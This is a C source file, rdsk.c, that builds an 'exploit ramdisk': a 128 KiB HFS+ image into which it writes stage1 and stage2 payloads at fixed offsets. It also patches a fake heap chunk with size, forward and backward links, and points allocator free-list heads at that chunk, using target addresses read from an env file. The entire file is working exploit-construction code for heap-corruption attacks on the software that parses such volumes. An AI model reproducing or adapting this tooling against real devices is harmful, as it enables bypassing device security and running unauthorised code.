/*
 * rdsk.c - host-side builder for the 128 KiB HFS+ exploit ramdisk.
 *
 * Image layout:
 *   - base.dmg template (raw 128 KiB HFS+ volume)
 *   - stage1.bin at 0x200, zero-padded to TARGET_STAGE1_LEN
 *   - stage2.bin at 0x4000, zero-padded to 0x4000
 *   - fake heap chunk and free-list heads patched in the Extents area,
 *     mapped from VA with offset = 0x1FE00 + (VA - TARGET_EXTENTS_BUF)
 */

#include "rdsk.h"

#include <ctype.h>
#include <errno.h>
#include <inttypes.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define kEnvFileMaxSize		4096u
#define kChunkSizeOffset	4u
#define kChunkLinkSize		4u

enum env_present {
	kPresentStage1Base	= 1u << 0,
	kPresentExtentsBuf	= 1u << 1,
	kPresentFakeBase	= 1u << 2,
	kPresentChunkHeader	= 1u << 3,
	kPresentMetadata	= 1u << 4,
	kPresentSizeField	= 1u << 5,
	kPresentBk		= 1u << 6,
	kPresentHeadOffsets	= 1u << 7,
	kPresentRequired	= kPresentStage1Base | kPresentExtentsBuf |
				  kPresentFakeBase | kPresentChunkHeader |
				  kPresentMetadata | kPresentSizeField |
				  kPresentBk | kPresentHeadOffsets
};

enum file_status {
	kFileOK = 0,
	kFileError,
	kFileTooLarge
};

struct required_field {
	unsigned int	bit;
	const char	*name;
};

static const struct required_field kRequiredFields[] = {
	{ kPresentStage1Base, "TARGET_STAGE1_BASE" },
	{ kPresentExtentsBuf, "TARGET_EXTENTS_BUF" },
	{ kPresentFakeBase, "TARGET_FAKE_BASE" },
	{ kPresentChunkHeader, "TARGET_CHUNK_HEADER" },
	{ kPresentMetadata, "TARGET_METADATA" },
	{ kPresentSizeField, "TARGET_SIZE_FIELD" },
	{ kPresentBk, "TARGET_BK" },
	{ kPresentHeadOffsets, "TARGET_HEAD_OFFSETS" }
};

static char *trim(char *string);
static int parse_u32(const char *string, uint32_t *value);
static char *strip_quotes(char *value);
static enum file_status read_file(const char *path, void *buffer,
				  size_t capacity, size_t *length);
static int write_file(const char *path, const void *buffer, size_t size);
static void report_file_error(const char *path, enum file_status status,
			      size_t limit);
static int parse_head_offsets(struct rdsk_env *env, char *value);
static int set_env_field(struct rdsk_env *env, const char *key,
			 const char *value, unsigned int *present);
static int patch_va(uint8_t *image, const struct rdsk_env *env,
		    uint32_t address, uint32_t value);

static char *
trim(char *string)
{
	size_t length;

	while (isspace((unsigned char)*string) != 0)
		string++;
	length = strlen(string);
	while (length > 0 && isspace((unsigned char)string[length - 1]) != 0)
		string[--length] = '\0';
	return string;
}

static int
parse_u32(const char *string, uint32_t *value)
{
	char *end;
	uintmax_t parsed;

	if (string == NULL || *string == '\0' || *string == '-')
		return -1;
	errno = 0;
	parsed = strtoumax(string, &end, 0);
	if (errno != 0 || end == string || *end != '\0' ||
	    parsed > UINT32_MAX)
		return -1;
	*value = (uint32_t)parsed;
	return 0;
}

static char *
strip_quotes(char *value)
{
	size_t length;

	length = strlen(value);
	if (length >= 2 && (value[0] == '"' || value[0] == '\'') &&
	    value[length - 1] == value[0]) {
		value[length - 1] = '\0';
		return value + 1;
	}
	return value;
}

static enum file_status
read_file(const char *path, void *buffer, size_t capacity, size_t *length)
{
	FILE *file;
	enum file_status status;
	long actual;
	int error;

	file = fopen(path, "rb");
	if (file == NULL)
		return kFileError;
	status = kFileError;
	error = 0;
	if (fseek(file, 0, SEEK_END) != 0) {
		error = errno;
		goto out;
	}
	actual = ftell(file);
	if (actual < 0) {
		error = errno;
		goto out;
	}
	if ((unsigned long)actual > capacity) {
		status = kFileTooLarge;
		goto out;
	}
	if (fseek(file, 0, SEEK_SET) != 0) {
		error = errno;
		goto out;
	}
	errno = 0;
	if (fread(buffer, 1, (size_t)actual, file) != (size_t)actual) {
		error = errno;
		goto out;
	}
	*length = (size_t)actual;
	status = kFileOK;
out:
	if (fclose(file) != 0 && status == kFileOK) {
		status = kFileError;
		error = errno;
	}
	if (status == kFileError)
		errno = (error != 0) ? error : EIO;
	return status;
}

static int
write_file(const char *path, const void *buffer, size_t size)
{
	FILE *file;
	bool ok;
	int error;

	file = fopen(path, "wb");
	if (file == NULL)
		return -1;
	ok = (fwrite(buffer, 1, size, file) == size);
	error = ok ? 0 : errno;
	if (fclose(file) != 0 && ok) {
		ok = false;
		error = errno;
	}
	if (!ok)
		errno = (error != 0) ? error : EIO;
	return ok ? 0 : -1;
}

static void
report_file_error(const char *path, enum file_status status, size_t limit)
{
	if (status == kFileTooLarge)
		fprintf(stderr, "rdsk: %s: file too large (limit %zu bytes)\n",
			path, limit);
	else
		fprintf(stderr, "rdsk: %s: %s\n", path, strerror(errno));
}

static int
parse_head_offsets(struct rdsk_env *env, char *value)
{
	char *cursor;
	char *token;
	uint32_t offset;

	cursor = value;
	while (*cursor != '\0') {
		while (isspace((unsigned char)*cursor) != 0)
			cursor++;
		if (*cursor == '\0')
			break;
		token = cursor;
		while (*cursor != '\0' && isspace((unsigned char)*cursor) == 0)
			cursor++;
		if (*cursor != '\0')
			*cursor++ = '\0';
		if (env->head_count >= kRDSKMaxHeadOffsets ||
		    parse_u32(token, &offset) < 0)
			return -1;
		env->head_offsets[env->head_count++] = offset;
	}
	return 0;
}

static int
set_env_field(struct rdsk_env *env, const char *key, const char *value,
	      unsigned int *present)
{
	if (strcmp(key, "TARGET_STAGE1_BASE") == 0) {
		if (parse_u32(value, &env->stage1_base) < 0)
			return -1;
		*present |= kPresentStage1Base;
	} else if (strcmp(key, "TARGET_STAGE2_BASE") == 0) {
		if (parse_u32(value, &env->stage2_base) < 0)
			return -1;
	} else if (strcmp(key, "TARGET_EXTENTS_BUF") == 0) {
		if (parse_u32(value, &env->extents_buf) < 0)
			return -1;
		*present |= kPresentExtentsBuf;
	} else if (strcmp(key, "TARGET_FAKE_BASE") == 0) {
		if (parse_u32(value, &env->fake_base) < 0)
			return -1;
		*present |= kPresentFakeBase;
	} else if (strcmp(key, "TARGET_CHUNK_HEADER") == 0) {
		if (parse_u32(value, &env->chunk_header) < 0)
			return -1;
		*present |= kPresentChunkHeader;
	} else if (strcmp(key, "TARGET_METADATA") == 0) {
		if (parse_u32(value, &env->metadata) < 0)
			return -1;
		*present |= kPresentMetadata;
	} else if (strcmp(key, "TARGET_SIZE_FIELD") == 0) {
		if (parse_u32(value, &env->size_field) < 0)
			return -1;
		*present |= kPresentSizeField;
	} else if (strcmp(key, "TARGET_BK") == 0) {
		if (parse_u32(value, &env->bk) < 0)
			return -1;
		*present |= kPresentBk;
	} else if (strcmp(key, "TARGET_STAGE1_LEN") == 0) {
		if (parse_u32(value, &env->stage1_max_size) < 0)
			return -1;
	} else {
		return 1;
	}
	return 0;
}

int
rdsk_env_load(const char *path, struct rdsk_env *env)
{
	char text[kEnvFileMaxSize];
	char *line;
	size_t length;
	enum file_status status;
	unsigned int present;
	size_t line_number;
	size_t index;
	int result;

	if (path == NULL || env == NULL)
		return -1;
	memset(env, 0, sizeof(*env));
	env->stage2_base = kRDSKDefaultStage2Base;
	env->stage1_max_size = kRDSKStage1MaxSize;

	status = read_file(path, text, sizeof(text) - 1, &length);
	if (status != kFileOK) {
		report_file_error(path, status, sizeof(text) - 1);
		return -1;
	}
	text[length] = '\0';

	result = -1;
	present = 0;
	line = text;
	line_number = 0;
	while (line != NULL && *line != '\0') {
		char *newline;
		char *cursor;
		char *equals;
		char *key;
		char *value;
		int field_status;

		line_number++;
		newline = strchr(line, '\n');
		if (newline != NULL)
			*newline = '\0';
		cursor = trim(line);
		line = (newline != NULL) ? newline + 1 : NULL;

		if (*cursor == '\0' || *cursor == '#')
			continue;
		if (strncmp(cursor, "export ", 7) == 0)
			cursor = trim(cursor + 7);
		equals = strchr(cursor, '=');
		if (equals == NULL) {
			fprintf(stderr, "rdsk: %s:%zu: expected NAME=VALUE\n",
				path, line_number);
			goto out;
		}
		*equals = '\0';
		key = trim(cursor);
		value = strip_quotes(trim(equals + 1));

		if (strcmp(key, "TARGET_HEAD_OFFSETS") == 0) {
			if (parse_head_offsets(env, value) < 0) {
				fprintf(stderr,
					"rdsk: %s:%zu: invalid TARGET_HEAD_OFFSETS\n",
					path, line_number);
				goto out;
			}
			present |= kPresentHeadOffsets;
			continue;
		}
		field_status = set_env_field(env, key, value, &present);
		if (field_status < 0) {
			fprintf(stderr,
				"rdsk: %s:%zu: invalid value for %s: '%s'\n",
				path, line_number, key, value);
			goto out;
		}
	}

	for (index = 0; index < sizeof(kRequiredFields) / sizeof(kRequiredFields[0]);
	     index++) {
		if ((present & kRequiredFields[index].bit) == 0)
			fprintf(stderr, "rdsk: %s: missing %s\n", path,
				kRequiredFields[index].name);
	}
	if ((present & kPresentRequired) != kPresentRequired)
		goto out;
	if (env->head_count == 0) {
		fprintf(stderr, "rdsk: %s: TARGET_HEAD_OFFSETS must not be empty\n",
			path);
		goto out;
	}
	if (env->stage1_max_size == 0 ||
	    env->stage1_max_size > kRDSKStage1MaxSize) {
		fprintf(stderr,
			"rdsk: %s: TARGET_STAGE1_LEN 0x%x is outside 1..0x%x\n",
			path, env->stage1_max_size, kRDSKStage1MaxSize);
		goto out;
	}
	result = 0;

out:
	return result;
}

static int
patch_va(uint8_t *image, const struct rdsk_env *env, uint32_t address,
	 uint32_t value)
{
	uint64_t offset;
	uint8_t *pointer;

	if (address < env->extents_buf) {
		fprintf(stderr,
			"rdsk: VA 0x%08x is below TARGET_EXTENTS_BUF (0x%08x)\n",
			address, env->extents_buf);
		return -1;
	}
	offset = (uint64_t)kRDSKExtentsOffset +
		 (uint64_t)(address - env->extents_buf);
	if (offset + sizeof(value) > kRDSKImageSize) {
		fprintf(stderr, "rdsk: VA 0x%08x is outside the image\n",
			address);
		return -1;
	}
	pointer = image + (size_t)offset;
	pointer[0] = (uint8_t)value;
	pointer[1] = (uint8_t)(value >> 8);
	pointer[2] = (uint8_t)(value >> 16);
	pointer[3] = (uint8_t)(value >> 24);
	return 0;
}

int
rdsk_build(const struct rdsk_env *env, const char *base_path,
	   const char *stage1_path, const char *stage2_path,
	   const char *out_path)
{
	uint8_t *image;
	enum file_status status;
	size_t base_length;
	size_t stage1_length;
	size_t stage2_length;
	size_t index;
	int result;

	if (env == NULL || base_path == NULL || stage1_path == NULL ||
	    stage2_path == NULL || out_path == NULL)
		return -1;

	image = calloc(1, kRDSKImageSize);
	if (image == NULL) {
		fprintf(stderr, "rdsk: out of memory allocating %u-byte image\n",
			kRDSKImageSize);
		return -1;
	}
	result = -1;

	status = read_file(base_path, image, kRDSKImageSize, &base_length);
	if (status != kFileOK) {
		report_file_error(base_path, status, kRDSKImageSize);
		goto out;
	}
	if (base_length != kRDSKImageSize) {
		fprintf(stderr, "rdsk: %s: expected %u bytes, got %zu\n",
			base_path, kRDSKImageSize, base_length);
		goto out;
	}
	memset(image + kRDSKStage1Offset, 0, env->stage1_max_size);
	memset(image + kRDSKStage2Offset, 0, kRDSKStage2MaxSize);

	status = read_file(stage1_path, image + kRDSKStage1Offset,
			   env->stage1_max_size, &stage1_length);
	if (status != kFileOK) {
		report_file_error(stage1_path, status, env->stage1_max_size);
		goto out;
	}
	if (stage1_length == 0) {
		fprintf(stderr, "rdsk: %s: file is empty\n", stage1_path);
		goto out;
	}
	status = read_file(stage2_path, image + kRDSKStage2Offset,
			   kRDSKStage2MaxSize, &stage2_length);
	if (status != kFileOK) {
		report_file_error(stage2_path, status, kRDSKStage2MaxSize);
		goto out;
	}
	if (stage2_length == 0) {
		fprintf(stderr, "rdsk: %s: file is empty\n", stage2_path);
		goto out;
	}

	/* Fake chunk: size at +4, fd at +chunk_header, bk after fd. */
	if (patch_va(image, env, env->fake_base + kChunkSizeOffset,
		     env->size_field) < 0 ||
	    patch_va(image, env, env->fake_base + env->chunk_header,
		     env->stage1_base) < 0 ||
	    patch_va(image, env,
		     env->fake_base + env->chunk_header + kChunkLinkSize,
		     env->bk) < 0)
		goto out;

	/* Free-list heads point at fake_base. */
	for (index = 0; index < env->head_count; index++) {
		if (patch_va(image, env,
			     env->metadata + env->head_offsets[index],
			     env->fake_base) < 0)
			goto out;
	}

	if (write_file(out_path, image, kRDSKImageSize) < 0) {
		fprintf(stderr, "rdsk: %s: %s\n", out_path, strerror(errno));
		goto out;
	}
	result = 0;

out:
	free(image);
	return result;
}
